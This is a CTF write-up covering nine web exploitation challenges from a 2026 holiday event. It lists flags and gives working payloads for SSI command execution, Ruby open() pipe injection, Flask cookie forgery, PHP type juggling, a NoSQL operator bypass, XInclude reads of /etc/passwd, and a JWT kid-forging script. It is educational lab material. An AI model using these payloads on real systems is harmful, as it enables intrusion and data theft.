# Hack The Holidays 2026 — CTF Writeups

Web exploitation writeups from Peshawar Pentesters' *Hack The Holidays 2026* CTF
(WebVerse Labs platform). Each challenge spins up a per-user instance; flags are
`WEBVERSE{...}`.

Player: **kanux_** — finished **130th of 1,071 players** from 92 countries (9 solves, 1,375 pts).

![Certificate of participation](certificate.png)

---

## Summary

| # | Challenge | Difficulty | Bug class | Flag |
|---|-----------|------------|-----------|------|
| 1 | Tockerry | Easy | Server-Side Includes (SSI) injection | `WEBVERSE{151612889247c82b08cdbaebf5ecfef3}` |
| 2 | Signed | Easy | Flask session forgery (weak secret) | `WEBVERSE{019c47712cbf69fa9fb97b752c1781b2}` |
| 3 | Menace | Easy | Blind SQL injection (SQLite OFFSET) | `WEBVERSE{2850eaccfebf5ecad4bebb6fa2b594c3}` |
| 4 | Opened | Medium | Ruby `Kernel#open` command injection (RCE) | `WEBVERSE{51277c381d292464a3e886cb8f4fcdb8}` |
| 5 | RelationWho | Medium | PHP type-juggling auth bypass | `WEBVERSE{a157275674ebd0ca2e00b23e5e50f3b0}` |
| 6 | DoubleFigure | Medium | Payment-step / business-logic bypass | `WEBVERSE{3c0c1b92caf82a757db9990631597736}` |
| 7 | Mealrun | Medium | NoSQL operator injection | `WEBVERSE{eb1e302d22c42d600ab675d525f0a98d}` |
| 8 | Clearclaim | Medium | XInclude LFI (XML upload) | `WEBVERSE{4da50be1258abcdd1229d63db6da59d2}` |
| 9 | Curbit | Medium | JWT `kid` key confusion | `WEBVERSE{48710977263b963c7263ff21d7891aa5}` |

---

## 1. Tockerry — SSI injection

**App:** a village notice board that builds each notice as its own page. Briefing
hinted the site "has run on the same server since 2004" and to look at "how it
builds each notice page."

That dates it to classic Apache Server-Side Includes. Notice pages are served as
`.shtml`, and the poster's name is written straight into the page, so the name
field is parsed by the SSI engine.

Posting a notice with the name set to an SSI directive:

```
<!--#exec cmd="cat /flag"-->
```

The rendered notice page executed the directive and printed the flag.

**Flag:** `WEBVERSE{151612889247c82b08cdbaebf5ecfef3}`

---

## 2. Signed — Flask session forgery

**App:** "Tallypoint," a privacy-first analytics dashboard. You're added as a
`viewer`; the owner Settings page holds a private export key. Briefing: the app is
"a little too confident that the signature can't be faked."

The `session` cookie is a Flask signed cookie. Its payload base64-decodes to:

```json
{"email":"...","role":"viewer","uid":2}
```

The signing secret was weak and cracked from the default wordlist with
`flask-unsign`:

```bash
flask-unsign --unsign --cookie '<cookie>' --wordlist <builtin>
# secret: super_secret_key2
```

Forged a cookie with elevated role (the server checks for `admin`, not `owner` —
that was the small trick) and read `/settings`:

```bash
flask-unsign --sign --cookie "{'email':'x@hackerhub.io','role':'admin','uid':1}" \
  --secret 'super_secret_key2'
curl -b "session=<forged>" https://<host>/settings
```

The owner data-export key on the Settings page was the flag.

**Flag:** `WEBVERSE{019c47712cbf69fa9fb97b752c1781b2}`

---

## 3. Menace — blind SQL injection

The `start` pagination parameter fed a SQLite `OFFSET` clause and was injectable.
Using it as a blind oracle, enumerated a hidden `staff_notes` table and extracted
its contents character by character, which held the flag.

**Flag:** `WEBVERSE{2850eaccfebf5ecad4bebb6fa2b594c3}`

---

## 4. Opened — Ruby `Kernel#open` command injection

**App:** "Portafilter," a community forum. Profile settings accept an avatar URL.

The backend passed the avatar URL straight to Ruby's `open()`. When a string
handed to `Kernel#open` begins with a pipe (`|`), Ruby runs the remainder as a
shell command — a well-known footgun.

Setting the avatar URL to:

```
|cat /flag
```

executed the command server-side and surfaced the flag.

**Flag:** `WEBVERSE{51277c381d292464a3e886cb8f4fcdb8}`

---

## 5. RelationWho — PHP type-juggling auth bypass

**App:** "Relately," a sign-in portal. The login endpoint consumed a JSON body and
compared the submitted password with a loose (`==`) comparison, classic PHP
type-juggling.

Sending the password as a boolean:

```json
{"username":"admin","password":true}
```

`"storedhash" == true` evaluates truthy in PHP, bypassing the check and granting
the admin session. The flag was on `/settings.php`.

**Flag:** `WEBVERSE{a157275674ebd0ca2e00b23e5e50f3b0}`

---

## 6. DoubleFigure — payment-step bypass

**App:** "DoubleFigure Fitness" signup with a paid "premium" plan.

The signup flow is `/signup/plan` → `/signup/payment` → `/signup/confirm`, but the
server never verified that payment actually happened. Selecting the premium plan
and jumping straight to confirmation:

```
POST /signup/plan      plan=premium
GET  /signup/confirm
```

provisioned a premium account without paying. The confirmation page returned the
flag.

> Note on instances: flags here rotate per instance. A flag only validates while
> that challenge is the *currently running* instance, so solve → submit → then
> switch.

**Flag:** `WEBVERSE{3c0c1b92caf82a757db9990631597736}`

---

## 7. Mealrun — NoSQL operator injection

**App:** "Mealrun," local food delivery. Checkout applies a promo code via
`GET /api/promo?code=X`, which returns a list the client filters for
`scope === "public"`.

The server does exact, case-sensitive matching — no SQLi, no prefix match, no
listing endpoint. The tell was that `promos` is returned as a *list* and the scope
check lives only on the client. The lookup is Mongo-backed and passes the query
value straight into the filter, so an operator object bypasses exact matching:

```
GET /api/promo?code[$ne]=zzz      # dumps all promos
```

(remember `curl -g` to disable glob parsing of `[`). Among the six returned promos
was a non-public one the UI hides:

```json
{
  "code": "MR-SETTLE-OPS",
  "scope": "internal",
  "kind": "ledger",
  "ledgerKey": "WEBVERSE{eb1e302d22c42d600ab675d525f0a98d}"
}
```

**Lesson:** when exact matching holds and `$`-operators are plausible (Mongo),
reach for NoSQL operator injection right after SQLi comes back clean.

**Flag:** `WEBVERSE{eb1e302d22c42d600ab675d525f0a98d}`

---

## 8. Clearclaim — XInclude LFI

**App:** "Clearclaim," a dental claims clearinghouse. The portal validates an
uploaded **XML** claim (`lxml`) via `POST /api/claims/validate` (multipart field
`claim`). The parsed subscriber name is echoed back in the JSON response — a read
channel.

Entity-based XXE was blocked (entities came back literal), but **XInclude** was
still enabled. A malformed doc returned a parse error, and an XInclude pointing at
a missing file returned "referenced template could not be resolved" — confirming
the parser was reaching for files.

Valid schema plus an XInclude in the reflected `<name>` field:

```xml
<?xml version="1.0"?>
<claim xmlns:xi="http://www.w3.org/2001/XInclude">
  <subscriber>
    <name><xi:include href="file:///flag.txt" parse="text"/></name>
    <memberId>M1</memberId>
  </subscriber>
  <payer>Delta</payer>
  <services><service><code>D1110</code><fee>120</fee></service></services>
</claim>
```

`/etc/passwd` confirmed the read; `file:///flag.txt` returned the flag. (`/app/app.py`
was readable too — full source disclosure.)

**Lesson:** if entity XXE is blocked on an `lxml` target, test XInclude — it's a
separate code path that's often left on.

**Flag:** `WEBVERSE{4da50be1258abcdd1229d63db6da59d2}`

---

## 9. Curbit — JWT `kid` key confusion

**App:** "Curbit," pay-by-plate parking with a driver role and a separate operator
console. Register a driver and the `curbit_session` cookie is a JWT whose header
is:

```json
{"alg":"HS256","kid":"static/brand/mark.svg","typ":"JWT"}
```

The `kid` is a **file path**, and the server uses that file's bytes as the HMAC
key. Since it's a public static asset, fetch it and re-sign a token with an
elevated role:

```python
import hmac, hashlib, json, base64, time
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=')
key = open('mark.svg','rb').read()                 # from /static/brand/mark.svg
hdr = {"alg":"HS256","kid":"static/brand/mark.svg","typ":"JWT"}
now = int(time.time())
pl  = {"sub":"x@mail.com","role":"operator","name":"x","iat":now,"exp":now+28800}
seg = b64(json.dumps(hdr,separators=(',',':')).encode()) + b'.' + \
      b64(json.dumps(pl ,separators=(',',':')).encode())
sig = b64(hmac.new(key, seg, hashlib.sha256).digest())
print((seg+b'.'+sig).decode())
```

The forged cookie opened the Operator console; the flag was the "Payout settlement
reference" in the Payouts panel.

**Lesson:** when a JWT `kid` points at a fetchable file instead of an opaque id,
the server is probably loading that file as the key — grab it and forge.

**Flag:** `WEBVERSE{48710977263b963c7263ff21d7891aa5}`

---

## Techniques covered

SSI injection · blind SQL injection · NoSQL operator injection · XXE / XInclude
LFI · Ruby `Kernel#open` RCE · PHP type juggling · business-logic / payment bypass
· JWT secret cracking · JWT `kid` key confusion.
